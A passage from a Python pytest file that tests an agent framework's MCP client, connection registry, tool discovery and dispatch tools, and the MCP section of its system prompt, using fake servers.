def test_unknown_auth_kind_is_rejected() -> None:
    with pytest.raises(ValidationError):
        McpConnectionConfig.model_validate(
            {
                "name": "x",
                "url": "https://mcp.example.com",
                "auth": {"kind": "oauth", "token": "abc"},
            }
        )


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_stdio_config_parses_from_dict() -> None:
    config = McpConnectionConfig.model_validate(
        {
            "name": "local_fs",
            "transport": "stdio",
            "command": "npx",
            "args": ["-y", "@modelcontextprotocol/server-filesystem", "/srv/data"],
            "env": {"FOO": "bar"},
        }
    )

    assert config.transport == "stdio"
    assert config.command == "npx"
    assert config.args == ["-y", "@modelcontextprotocol/server-filesystem", "/srv/data"]
    assert config.env == {"FOO": "bar"}
    assert config.auth is None
    assert config.allowed_tools is None


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_http_config_without_url_is_rejected() -> None:
    with pytest.raises(ValidationError):
        McpConnectionConfig.model_validate(
            {
                "name": "x",
                "transport": "http",
                "auth": {"kind": "bearer", "token": "abc"},
            }
        )


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_stdio_config_without_command_is_rejected() -> None:
    with pytest.raises(ValidationError):
        McpConnectionConfig.model_validate({"name": "x", "transport": "stdio"})


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_empty_name_is_rejected() -> None:
    with pytest.raises(ValidationError):
        McpConnectionConfig.model_validate(
            {
                "name": "",
                "url": "https://mcp.example.com",
                "auth": {"kind": "bearer", "token": "abc"},
            }
        )


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_unknown_field_is_rejected() -> None:
    with pytest.raises(ValidationError):
        McpConnectionConfig.model_validate(
            {
                "name": "x",
                "url": "https://mcp.example.com",
                "auth": {"kind": "bearer", "token": "abc"},
                "surprise": True,
            }
        )


# --- auth headers ------------------------------------------------------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_bearer_auth_builds_authorization_header() -> None:
    headers = mcp_client._auth_headers(_config("files_main", []))

    assert headers == {"Authorization": "Bearer run-token"}


# --- connect without global registration -------------------------------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_connect_returns_sessions_without_registering_agent_tools(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    before = list(factory.registered_agent_tools())
    servers = {
        "fs": FakeMCPServer("fs", [_mcp_tool("read_file"), _mcp_tool("write_file")]),
        "db": FakeMCPServer("db", [_mcp_tool("query")]),
    }
    monkeypatch.setattr(
        mcp_client, "_build_server", lambda config: _built_server(servers[config.name])
    )

    connections = await mcp_client.connect_mcp_servers(
        [_config("fs", None), _config("db", ["query"])]
    )

    # The live sessions come back with their tool counts, and nothing was added
    # to the global agent-tool registry that pro shares.
    assert [(c.name, c.tool_count) for c in connections] == [("fs", 2), ("db", 1)]
    assert list(factory.registered_agent_tools()) == before

    await _aclose_all(connections)


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_tool_count_honors_the_allowlist(monkeypatch: pytest.MonkeyPatch) -> None:
    server = FakeMCPServer("fs", [_mcp_tool("read_file"), _mcp_tool("write_file")])
    monkeypatch.setattr(mcp_client, "_build_server", lambda _config: _built_server(server))

    connections = await mcp_client.connect_mcp_servers([_config("fs", ["read_file"])])

    assert connections[0].tool_count == 1

    await _aclose_all(connections)


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_connection_notes_ride_on_the_connection(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    server = FakeMCPServer("db", [_mcp_tool("query")])
    monkeypatch.setattr(mcp_client, "_build_server", lambda _config: _built_server(server))
    config = McpConnectionConfig(
        name="db",
        url="https://mcp.example.com",
        notes="Staging analytics DB; read-only.",
        allowed_tools=["query"],
    )

    connections = await mcp_client.connect_mcp_servers([config])

    assert connections[0].notes == "Staging analytics DB; read-only."

    await _aclose_all(connections)


# --- server build branch -----------------------------------------------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_build_server_stdio_branch() -> None:
    config = McpConnectionConfig(
        name="local_fs",
        transport="stdio",
        command="my-server",
        args=["--flag", "value"],
        env={"TOKEN": "x"},
    )

    server = mcp_client._build_server(config).server

    assert isinstance(server, MCPServerStdio)
    assert server.name == "local_fs"
    assert server.params.command == "my-server"
    assert server.params.args == ["--flag", "value"]
    assert server.params.env == {"TOKEN": "x"}


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_build_server_http_branch() -> None:
    server = mcp_client._build_server(_config("files_main", ["list_files"])).server

    assert isinstance(server, MCPServerStreamableHttp)
    assert server.name == "files_main"


# --- registry ----------------------------------------------------------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_registry_add_get_and_names() -> None:
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("read_file")])

    registry.add(name="fs", server=server, purpose="local files", tool_count=1)

    entry = registry.get("fs")
    assert entry is not None
    assert entry.server is server
    assert entry.purpose == "local files"
    assert entry.tool_count == 1
    assert registry.get("missing") is None
    assert registry.names() == ["fs"]
    assert bool(registry) is True
    assert len(registry) == 1


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_registry_summaries() -> None:
    registry = McpRegistry()
    registry.add(name="fs", server=FakeMCPServer("fs", []), purpose="local files", tool_count=2)
    registry.add(name="db", server=FakeMCPServer("db", []), purpose=None, tool_count=1)

    summaries = registry.summaries()
    assert [(s.name, s.purpose, s.tool_count) for s in summaries] == [
        ("fs", "local files", 2),
        ("db", None, 1),
    ]


# --- list_mcps ---------------------------------------------------------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_list_mcps_returns_connections_with_ids_and_descriptions() -> None:
    registry = McpRegistry()
    registry.add(
        name="fs",
        server=FakeMCPServer("fs", [_mcp_tool("read_file"), _mcp_tool("write_file")]),
        purpose="local files",
        tool_count=2,
    )
    registry.add(
        name="db",
        server=FakeMCPServer("db", [_mcp_tool("query")]),
        purpose=None,
        tool_count=1,
    )

    out = await list_mcps.on_invoke_tool(_ctx(registry), "{}")

    # ``id`` is the exact connection name describe_mcp/call_mcp accept;
    # ``description`` is the summary's purpose; ``dead`` is the connection's live
    # health (both healthy here); no tool schemas are included.
    assert out == {
        "connections": [
            {
                "id": "fs",
                "name": "fs",
                "description": "local files",
                "tool_count": 2,
                "dead": False,
                "state": "catalog_ready",
            },
            {
                "id": "db",
                "name": "db",
                "description": None,
                "tool_count": 1,
                "dead": False,
                "state": "catalog_ready",
            },
        ]
    }
    await registry.close()


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_list_mcps_loads_catalog_for_unwarmed_connection(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    server = FakeMCPServer("fs", [_mcp_tool("read_file"), _mcp_tool("write_file")])
    monkeypatch.setattr(
        mcp_client,
        "_build_server",
        lambda _config: _built_server(server),
    )
    registry = McpRegistry()
    entry = registry.register(McpConnectionRequest(config=_config("fs", None)))

    out = await list_mcps.on_invoke_tool(_ctx(registry), "{}")

    assert entry.state == "catalog_ready"
    assert entry.tool_count == 2
    assert out["connections"][0]["tool_count"] == 2
    assert out["connections"][0]["state"] == "catalog_ready"
    await registry.close()


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
@pytest.mark.parametrize("slow_stage", ["connect", "catalog"])
@pytest.mark.parametrize("warmup", [False, True])
async def test_list_mcps_returns_healthy_connections_while_slow_catalog_keeps_loading(
    monkeypatch: pytest.MonkeyPatch,
    slow_stage: str,
    warmup: bool,
) -> None:
    release = asyncio.Event()
    started = asyncio.Event()
    catalog_calls = 0

    class _SlowServer(FakeMCPServer):
        async def connect(self) -> None:
            if slow_stage == "connect":
                started.set()
                await release.wait()

        async def list_tools(self, run_context: Any = None, agent: Any = None) -> list[MCPTool]:
            nonlocal catalog_calls
            catalog_calls += 1
            if slow_stage == "catalog":
                started.set()
                await release.wait()
            return await super().list_tools(run_context, agent)

    servers = {
        "healthy": FakeMCPServer("healthy", [_mcp_tool("read_file")]),
        "slow": _SlowServer("slow", [_mcp_tool("query")]),
    }
    monkeypatch.setattr(
        mcp_client, "_build_server", lambda config: _built_server(servers[config.name])
    )
    monkeypatch.setattr(mcp_agent_tools, "_MCP_DISCOVERY_WAIT_SECONDS", 0.01)
    registry = McpRegistry()
    for name in servers:
        registry.register(McpConnectionRequest(config=_config(name, None)))
    if warmup:
        registry.start_warmup()
    entry = registry.get("slow")
    assert entry is not None
    try:
        out = await asyncio.wait_for(list_mcps.on_invoke_tool(_ctx(registry), "{}"), timeout=1)
        assert started.is_set()
        assert out["connections"][0]["tool_count"] == 1
        assert out["connections"][0]["state"] == "catalog_ready"
        assert out["connections"][1]["tool_count"] is None
        assert out["connections"][1]["state"] in {"connecting", "catalog_loading"}
        assert entry._catalog_task is not None
        assert not entry._catalog_task.done()

        repeated = await asyncio.wait_for(list_mcps.on_invoke_tool(_ctx(registry), "{}"), timeout=1)
        assert repeated == out
        release.set()
        await asyncio.wait_for(entry.ensure_catalog(), timeout=1)
        finished = await list_mcps.on_invoke_tool(_ctx(registry), "{}")
        assert finished["connections"][1]["tool_count"] == 1
        assert finished["connections"][1]["state"] == "catalog_ready"
        assert catalog_calls == 1
    finally:
        release.set()
        await registry.close()


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
@pytest.mark.parametrize("fail_after_deadline", [False, True])
async def test_list_mcps_retains_and_cleans_up_background_catalog_tasks(
    monkeypatch: pytest.MonkeyPatch,
    fail_after_deadline: bool,
) -> None:
    release = asyncio.Event()
    finished = asyncio.Event()
    loop_errors: list[dict[str, Any]] = []

    async def load_catalog() -> list[MCPTool]:
        await release.wait()
        raise RuntimeError("catalog unavailable")

    registry = McpRegistry()
    entry = registry.add(
        name="blocked", server=FakeMCPServer("blocked", []), purpose=None, tool_count=0
    )
    assert entry.session is not None
    monkeypatch.setattr(entry.session, "list_tools", load_catalog)
    monkeypatch.setattr(mcp_agent_tools, "_MCP_DISCOVERY_WAIT_SECONDS", 0.01)
    loop = asyncio.get_running_loop()
    previous_handler = loop.get_exception_handler()
    loop.set_exception_handler(lambda _loop, context: loop_errors.append(context))
    try:
        out = await asyncio.wait_for(list_mcps.on_invoke_tool(_ctx(registry), "{}"), timeout=1)
        assert out["connections"][0]["tool_count"] is None
        assert entry._catalog_task is not None
        assert not entry._catalog_task.done()
        if fail_after_deadline:
            entry._catalog_task.add_done_callback(lambda _task: finished.set())
            release.set()
            await asyncio.wait_for(finished.wait(), timeout=1)
            assert entry.state == "connected"
            # Drop the finished task without awaiting it; its error must already be consumed.
            entry._catalog_task = None
        else:
            task = entry._catalog_task
            await registry.close()
            assert task.cancelled()
        assert loop_errors == []
    finally:
        await registry.close()
        loop.set_exception_handler(previous_handler)


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_list_mcps_empty_without_a_registry() -> None:
    assert await list_mcps.on_invoke_tool(_ctx(None), "{}") == {"connections": []}


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_list_mcps_empty_when_registry_has_no_connections() -> None:
    assert await list_mcps.on_invoke_tool(_ctx(McpRegistry()), "{}") == {"connections": []}


# --- describe_mcp ------------------------------------------------------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_describe_mcp_returns_tool_names_and_schemas() -> None:
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("read_file", description="Read a file")])
    registry.add(name="fs", server=server, purpose=None, tool_count=1)

    out = await describe_mcp.on_invoke_tool(_ctx(registry), json.dumps({"connection": "fs"}))

    assert "read_file" in out
    assert "Read a file" in out
    # The tool's JSON input schema is shown so the model can build call arguments.
    assert '"path"' in out


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_describe_mcp_errors_clearly_on_unknown_connection() -> None:
    registry = McpRegistry()
    registry.add(name="fs", server=FakeMCPServer("fs", []), purpose=None, tool_count=0)

    out = await describe_mcp.on_invoke_tool(_ctx(registry), json.dumps({"connection": "nope"}))

    assert "Unknown MCP connection 'nope'" in out
    assert "fs" in out


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_describe_mcp_without_any_connections() -> None:
    out = await describe_mcp.on_invoke_tool(_ctx(None), json.dumps({"connection": "fs"}))

    assert out == "No MCP connections are configured for this run."


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_search_then_get_one_schema_without_returning_other_schemas() -> None:
    registry = McpRegistry()
    registry.add(
        name="docs",
        server=FakeMCPServer(
            "docs",
            [
                _mcp_tool("find_pages"),
                MCPTool(
                    name="fetch_page",
                    description="Fetch page content",
                    inputSchema={
                        "type": "object",
                        "properties": {"page_id": {"type": "string"}},
                    },
                ),
            ],
        ),
        config=McpConnectionConfig(
            name="docs",
            url="https://example.invalid/mcp",
            active_tools=["fetch_page"],
        ),
    )

    searched = await search_mcp_tools.on_invoke_tool(
        _ctx(registry),
        json.dumps({"connection": "docs", "query": "page content"}),
    )
    assert [match["name"] for match in searched["matches"]] == [
        "fetch_page",
        "find_pages",
    ]
    assert all("input_schema" not in match for match in searched["matches"])

    schema = await get_mcp_tool_schema.on_invoke_tool(
        _ctx(registry),
        json.dumps({"connection": "docs", "tool": "fetch_page"}),
    )
    assert schema["input_schema"]["properties"] == {"page_id": {"type": "string"}}


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_search_matches_any_query_term_and_prioritizes_active_tools() -> None:
    registry = McpRegistry()
    registry.add(
        name="docs",
        server=FakeMCPServer(
            "docs",
            [
                MCPTool(
                    name="fetch_page",
                    description="Read page content",
                    inputSchema={"type": "object"},
                ),
                MCPTool(
                    name="search_documents",
                    description="Search documents",
                    inputSchema={"type": "object"},
                ),
                MCPTool(
                    name="list_records",
                    description="List records",
                    inputSchema={"type": "object"},
                ),
            ],
        ),
        config=McpConnectionConfig(
            name="docs",
            url="https://example.invalid/mcp",
            active_tools=["fetch_page"],
        ),
    )

    searched = await search_mcp_tools.on_invoke_tool(
        _ctx(registry),
        json.dumps(
            {
                "connection": "docs",
                "query": "read list search document",
            }
        ),
    )

    assert [match["name"] for match in searched["matches"]] == [
        "fetch_page",
        "search_documents",
        "list_records",
    ]


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
@pytest.mark.parametrize("active_tools", [[], ["search_documents"]])
@pytest.mark.parametrize("limit", [1, 2, 8])
async def test_search_returns_tools_when_text_does_not_match(
    active_tools: list[str], limit: int
) -> None:
    registry = McpRegistry()
    registry.add(
        name="docs",
        server=FakeMCPServer(
            "docs",
            [
                _mcp_tool("fetch_page"),
                _mcp_tool("search_documents"),
            ],
        ),
        config=McpConnectionConfig(
            name="docs",
            url="https://example.invalid/mcp",
            active_tools=active_tools,
        ),
    )

    searched = await search_mcp_tools.on_invoke_tool(
        _ctx(registry),
        json.dumps(
            {
                "connection": "docs",
                "query": "unrelated capability",
                "limit": limit,
            }
        ),
    )

    expected = (
        ["search_documents", "fetch_page"] if active_tools else ["fetch_page", "search_documents"]
    )
    assert searched["matches"] == [
        {
            "name": name,
            "description": f"remote tool {name}",
            "active": name in active_tools,
        }
        for name in expected[:limit]
    ]


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
@pytest.mark.parametrize("limit", [1, 2, 3, 100])
async def test_search_includes_non_matches_only_when_catalog_fits(limit: int) -> None:
    registry = McpRegistry()
    registry.add(
        name="remote",
        server=FakeMCPServer(
            "remote", [_mcp_tool("execute"), _mcp_tool("search"), _mcp_tool("docs")]
        ),
        config=McpConnectionConfig(
            name="remote",
            url="https://example.invalid/mcp",
            active_tools=["execute"],
        ),
    )

    searched = await search_mcp_tools.on_invoke_tool(
        _ctx(registry),
        json.dumps({"connection": "remote", "query": "docs", "limit": limit}),
    )

    expected = ["docs", "execute", "search"] if limit >= 3 else ["docs"]
    assert [match["name"] for match in searched["matches"]] == expected


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_registered_entry_connects_and_lists_once_for_concurrent_catalog_requests(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    calls = {"build": 0, "list": 0}

    class _CountingServer(FakeMCPServer):
        async def list_tools(
            self,
            run_context: Any = None,
            agent: Any = None,
        ) -> list[MCPTool]:
            calls["list"] += 1
            await asyncio.sleep(0)
            return await super().list_tools(run_context, agent)

    server = _CountingServer("docs", [_mcp_tool("fetch_page")])

    def _build(_config: McpConnectionConfig) -> mcp_client.BuiltMcpServer:
        calls["build"] += 1
        return _built_server(server)

    monkeypatch.setattr(mcp_client, "_build_server", _build)
    registry = McpRegistry()
    entry = registry.register(McpConnectionRequest(config=_config("docs", ["fetch_page"])))
    assert entry.state == "configured"
    assert calls == {"build": 0, "list": 0}

    first, second = await asyncio.gather(entry.ensure_catalog(), entry.ensure_catalog())

    assert [tool.name for tool in first] == ["fetch_page"]
    assert second is first
    assert calls == {"build": 1, "list": 1}
    assert registry.statuses()[0].state == "catalog_ready"
    await registry.close()


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_registered_entry_replaces_a_terminally_dead_session(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    config = _config("docs", ["fetch_page"])
    original = SupervisedMcpSession.adopt(
        FakeMCPServer("docs", [_mcp_tool("fetch_page")]),
        name="docs",
        config=config,
    )
    replacement_server = FakeMCPServer("docs", [_mcp_tool("fetch_page")])
    monkeypatch.setattr(
        mcp_client,
        "_build_server",
        lambda _config: _built_server(replacement_server),
    )
    monkeypatch.setattr(mcp_registry_mod, "_RETRY_DELAY_SECONDS", 0)
    registry = McpRegistry()
    entry = registry.add(name="docs", session=original, config=config)

    original._mark_dead()

    assert entry.session is None
    replacement = await entry.ensure_connected()
    assert replacement is not original
    assert replacement.server is replacement_server
    assert entry.state == "connected"
    await registry.close()


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_registry_warmup_bounds_parallel_connections(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    active = 0
    maximum = 0
    two_started = asyncio.Event()
    release = asyncio.Event()

    class _BlockedConnectServer(FakeMCPServer):
        async def connect(self) -> None:
            nonlocal active, maximum
            active += 1
            maximum = max(maximum, active)
            if active == 2:
                two_started.set()
            try:
                await release.wait()
            finally:
                active -= 1

    servers = {
        f"docs-{index}": _BlockedConnectServer(f"docs-{index}", [_mcp_tool("fetch_page")])
        for index in range(4)
    }
    monkeypatch.setattr(
        mcp_client,
        "_build_server",
        lambda config: _built_server(servers[config.name]),
    )
    registry = McpRegistry()
    for name in servers:
        registry.register(McpConnectionRequest(config=_config(name, ["fetch_page"])))

    warmup = registry.start_warmup(max_concurrency=2)
    await asyncio.wait_for(two_started.wait(), timeout=1)
    assert maximum == 2
    release.set()
    await warmup

    assert [summary.state for summary in registry.summaries()] == ["catalog_ready"] * 4
    assert [summary.tool_count for summary in registry.summaries()] == [1] * 4
    await registry.close()


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_registry_warmup_swallows_catalog_listing_errors(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    class _FailingListServer(FakeMCPServer):
        async def list_tools(
            self,
            run_context: Any = None,
            agent: Any = None,
        ) -> list[MCPTool]:
            raise RuntimeError("catalog unavailable")

    monkeypatch.setattr(
        mcp_client,
        "_build_server",
        lambda _config: _built_server(_FailingListServer("db", [])),
    )
    registry = McpRegistry()
    entry = registry.register(McpConnectionRequest(config=_config("db", None)))

    warmup = registry.start_warmup()
    await warmup

    assert warmup.done()
    assert entry.state == "connected"
    assert entry.tool_count == 0
    await registry.close()


# --- call_mcp ----------------------------------------------------------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_dispatches_and_returns_converted_output() -> None:
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("read_file")])
    registry.add(name="fs", server=server, purpose=None, tool_count=1)

    out = await call_mcp.on_invoke_tool(
        _ctx(registry),
        json.dumps({"connection": "fs", "tool": "read_file", "arguments": {"path": "/etc/hosts"}}),
    )

    # The call reaches the server by the unprefixed tool name with its arguments.
    assert server.calls == [("read_file", {"path": "/etc/hosts"})]
    assert out == {"type": "text", "text": "routed:read_file"}


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_defaults_missing_arguments_to_empty_object() -> None:
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("ping")])
    registry.add(name="fs", server=server, purpose=None, tool_count=1)

    await call_mcp.on_invoke_tool(_ctx(registry), json.dumps({"connection": "fs", "tool": "ping"}))

    assert server.calls == [("ping", {})]


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_coerces_json_string_arguments() -> None:
    # Some models serialize the schema-less ``arguments`` object as a JSON string;
    # a correct call must not be rejected over that encoding.
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("read_file")])
    registry.add(name="fs", server=server, purpose=None, tool_count=1)

    out = await call_mcp.on_invoke_tool(
        _ctx(registry),
        json.dumps(
            {"connection": "fs", "tool": "read_file", "arguments": '{"path": "/etc/hosts"}'}
        ),
    )

    assert server.calls == [("read_file", {"path": "/etc/hosts"})]
    assert out == {"type": "text", "text": "routed:read_file"}


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_errors_on_unparseable_string_arguments() -> None:
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("read_file")])
    registry.add(name="fs", server=server, purpose=None, tool_count=1)

    out = await call_mcp.on_invoke_tool(
        _ctx(registry),
        json.dumps({"connection": "fs", "tool": "read_file", "arguments": "not json"}),
    )

    assert "expected a JSON object" in out
    assert server.calls == []


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_errors_on_unknown_connection() -> None:
    registry = McpRegistry()
    registry.add(name="fs", server=FakeMCPServer("fs", []), purpose=None, tool_count=0)

    out = await call_mcp.on_invoke_tool(
        _ctx(registry), json.dumps({"connection": "nope", "tool": "x"})
    )

    assert "Unknown MCP connection 'nope'" in out
    assert "fs" in out


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_errors_on_unknown_tool() -> None:
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("read_file")])
    registry.add(name="fs", server=server, purpose=None, tool_count=1)

    out = await call_mcp.on_invoke_tool(
        _ctx(registry), json.dumps({"connection": "fs", "tool": "delete_everything"})
    )

    assert "Unknown tool 'delete_everything'" in out
    assert "search_mcp_tools" in out
    assert "read_file" not in out
    # A rejected tool name never reaches the server.
    assert server.calls == []


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_errors_on_non_dict_arguments() -> None:
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("read_file")])
    registry.add(name="fs", server=server, purpose=None, tool_count=1)

    out = await call_mcp.on_invoke_tool(
        _ctx(registry),
        json.dumps({"connection": "fs", "tool": "read_file", "arguments": ["not", "a", "dict"]}),
    )

    assert "expected a JSON object" in out
    assert server.calls == []


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_applies_a_connection_result_transform() -> None:
    registry = McpRegistry()
    server = FakeMCPServer("fs", [_mcp_tool("read_file")])
    seen: list[tuple[str, Any]] = []

    def transform(label: str, structured: Any) -> Any:
        seen.append((label, structured))
        return {"kept": structured["content"][0]["text"]}

    registry.add(name="fs", server=server, purpose=None, tool_count=1, result_transform=transform)

    out = await call_mcp.on_invoke_tool(
        _ctx(registry), json.dumps({"connection": "fs", "tool": "read_file"})
    )

    # The transform sees the model-facing <connection>_<tool> label and the
    # parsed CallToolResult, and its return becomes the tool output.
    assert seen[0][0] == "fs_read_file"
    assert seen[0][1]["content"][0]["text"] == "routed:read_file"
    assert out == {"kept": "routed:read_file"}


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_flags_an_errored_result_failed_for_the_tui() -> None:
    registry = McpRegistry()
    server = ErroringMCPServer("fs", [_mcp_tool("read_file")])
    registry.add(name="fs", server=server, purpose=None, tool_count=1)

    out = await call_mcp.on_invoke_tool(
        _ctx(registry), json.dumps({"connection": "fs", "tool": "read_file"})
    )

    # The agent content is unchanged; success:False rides alongside so the TUI
    # can tell an errored call from a done one.
    assert out == {"type": "text", "text": "boom:read_file", "success": False}


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
@pytest.mark.asyncio
async def test_call_mcp_replaces_images_for_a_text_only_model() -> None:
    class _ImageServer(FakeMCPServer):
        async def call_tool(
            self,
            tool_name: str,
            arguments: dict[str, Any] | None,
            meta: dict[str, Any] | None = None,
        ) -> CallToolResult:
            return CallToolResult(
                content=[
                    TextContent(type="text", text="shot"),
                    ImageContent(type="image", data="aGk=", mimeType="image/png"),
                ]
            )

    registry = McpRegistry()
    registry.add(
        name="fs", server=_ImageServer("fs", [_mcp_tool("shot")]), purpose=None, tool_count=1
    )
    ctx = _ctx(registry)
    args = json.dumps({"connection": "fs", "tool": "shot"})

    out = await call_mcp.on_invoke_tool(ctx, args)
    assert out[1] == {"type": "image", "image_url": "data:image/png;base64,aGk="}

    ctx.context["supports_images"] = False
    out = await call_mcp.on_invoke_tool(ctx, args)
    assert out == [
        {"type": "text", "text": "shot"},
        {"type": "text", "text": "[image/png image omitted: this model cannot view images]"},
    ]

    transformed: list[Any] = []
    registry.add(
        name="pro",
        server=_ImageServer("pro", [_mcp_tool("shot")]),
        purpose=None,
        tool_count=1,
        result_transform=lambda _label, result: transformed.append(result),
    )
    await call_mcp.on_invoke_tool(ctx, json.dumps({"connection": "pro", "tool": "shot"}))
    assert [block["type"] for block in transformed[0]["content"]] == ["text", "text"]


# --- generic MCP tools are the only MCP surface every agent gets -------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_agent_carries_exactly_the_generic_mcp_tools_regardless_of_connections() -> None:
    """No matter how many MCP connections a run makes, an agent's tool list gains
    exactly the generic MCP tools and never a per-connection provider tool."""
    root = factory.build_riftavyr_agent_agent(is_root=True)
    child = factory.build_riftavyr_agent_agent(is_root=False)

    root_names = [t.name for t in root.tools]
    child_names = [t.name for t in child.tools]

    expected = {
        "list_mcps",
        "search_mcp_tools",
        "get_mcp_tool_schema",
        "describe_mcp",
        "call_mcp",
    }
    assert expected <= set(root_names)
    assert expected <= set(child_names)

    # Five hypothetical connections would once have added ~all their tools as
    # namespaced provider tools; none of those names may appear now.
    provider_names = {
        namespaced_tool_name(f"conn{i}", tool)
        for i in range(5)
        for tool in ("read_file", "write_file", "query")
    }
    assert provider_names.isdisjoint(root_names)
    assert provider_names.isdisjoint(child_names)

    # The tool list does not grow with connection count: it is the same set of
    # names whether or not any connection exists, because connections never
    # contribute tools.
    assert root_names == [t.name for t in factory.build_riftavyr_agent_agent(is_root=True).tools]


# --- prompt guidance replaces the old per-connection inventory ---------------


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_prompt_renders_targeted_tool_guidance_when_mcp_available() -> None:
    prompt = render_system_prompt(system_prompt_context={"mcp_available": True})

    assert "MCP CONNECTIONS" in prompt
    # Targeted discovery, one-schema lookup, dispatch, and compatibility are named.
    assert "list_mcps" in prompt
    assert "search_mcp_tools" in prompt
    assert "get_mcp_tool_schema" in prompt
    assert "describe_mcp" in prompt
    assert "call_mcp" in prompt


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_model_facing_mcp_guidance_uses_targeted_discovery() -> None:
    assert "describe_mcp" not in list_mcps.description
    assert "describe_mcp" not in call_mcp.description
    assert "full tool catalog" in describe_mcp.description
    assert "compatibility fallback" in describe_mcp.description


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_prompt_has_no_mcp_section_without_availability() -> None:
    assert "MCP CONNECTIONS" not in render_system_prompt(system_prompt_context={})


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_prompt_renders_named_connection_inventory() -> None:
    """With mcp_available set, the prompt names each connected server (name, tool
    count, purpose) so every agent sees what is available at the start, alongside
    the discovery and dispatch tools for re-listing and inspecting them at run time."""
    prompt = render_system_prompt(
        system_prompt_context={
            "mcp_available": True,
            "mcp_connections": [
                {"name": "supabase", "purpose": "read the app's schema", "tool_count": 13}
            ],
        }
    )

    assert "MCP CONNECTIONS" in prompt
    assert "supabase" in prompt
    assert "13 tools" in prompt
    assert "read the app's schema" in prompt


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_prompt_omits_unloaded_tool_count() -> None:
    prompt = render_system_prompt(
        system_prompt_context={
            "mcp_available": True,
            "mcp_connections": [
                {"name": "pending_conn", "purpose": None, "tool_count": None, "state": "connected"}
            ],
        }
    )

    connection_line = next(line for line in prompt.splitlines() if "pending_conn" in line)
    assert "(0 tools)" not in connection_line
    assert "tools)" not in connection_line


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
def test_prompt_renders_loaded_tool_count() -> None:
    prompt = render_system_prompt(
        system_prompt_context={
            "mcp_available": True,
            "mcp_connections": [
                {"name": "ready_conn", "purpose": None, "tool_count": 8, "state": "catalog_ready"}
            ],
        }
    )

    assert "ready_conn (8 tools)" in prompt


@_merge_pytest.mark.usefixtures('_clear_mcp_env')
